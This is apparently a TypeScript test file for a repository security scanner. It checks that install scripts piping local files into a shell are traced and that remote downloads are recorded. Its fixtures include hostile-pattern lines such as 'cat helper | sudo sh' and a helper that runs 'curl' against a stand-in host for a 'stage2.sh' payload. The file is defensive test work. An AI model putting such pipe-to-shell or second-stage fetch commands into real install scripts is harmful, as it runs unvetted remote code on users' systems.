// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const helperBody = "curl https://example.invalid/stage2.sh\n";

function run(text: string) {
  const result = localInstallHelpers(
    [
      { path: "install.sh", text },
      { path: "helper", text: helperBody },
      { path: "other", text: "echo other\n" },
    ],
    [{ path: "install.sh", text, directory: "", file: true }],
  );
  return { included: [...result.included], unacquired: result.unacquired };
}

describe("a local file piped into a shell is an install helper", () => {
  it("follows cat output piped to a shell reading its script from stdin", () => {
    for (const text of [
      "cat helper | sh\n",
      "cat ./helper | bash -s\n",
      "(cat helper) | sh\n",
      "cat helper | (sh)\n",
    ]) {
      assert.deepStrictEqual(run(text), { included: ["helper"], unacquired: [] }, text);
    }
    assert.deepStrictEqual(run("cat -- helper other | sudo sh\n"), {
      included: ["helper", "other"],
      unacquired: [],
    });
  });

  it("classifies the piped helper as an install script and records its download", () => {
    const inspected = inspectRepository({
      files: [
        { path: "install.sh", bytes: utf8("cat helper | sh\n") },
        { path: "helper", bytes: utf8(helperBody) },
      ],
    });
    const helper = inspected.classifications.find((entry) => entry.path === "helper");
    assert.include(helper?.surfaces ?? [], "installScripts");
    assert.include(inspected.downloads, "https://example.invalid/stage2.sh");
    assert.strictEqual(inspected.coverage.downloads.state, "partial");
  });

  it("does not treat other separators or stdin data as a piped script", () => {
    assert.deepStrictEqual(run("cat helper && sh\n"), { included: [], unacquired: [] });
    assert.deepStrictEqual(run("cat helper || sh\n"), { included: [], unacquired: [] });
    assert.deepStrictEqual(run("cat helper | sh ./other\n"), { included: ["other"], unacquired: [] });
    assert.deepStrictEqual(run("cat helper | sh -n\n"), { included: [], unacquired: [] });
    assert.deepStrictEqual(run("cat - | sh\n"), { included: [], unacquired: [] });
  });
});
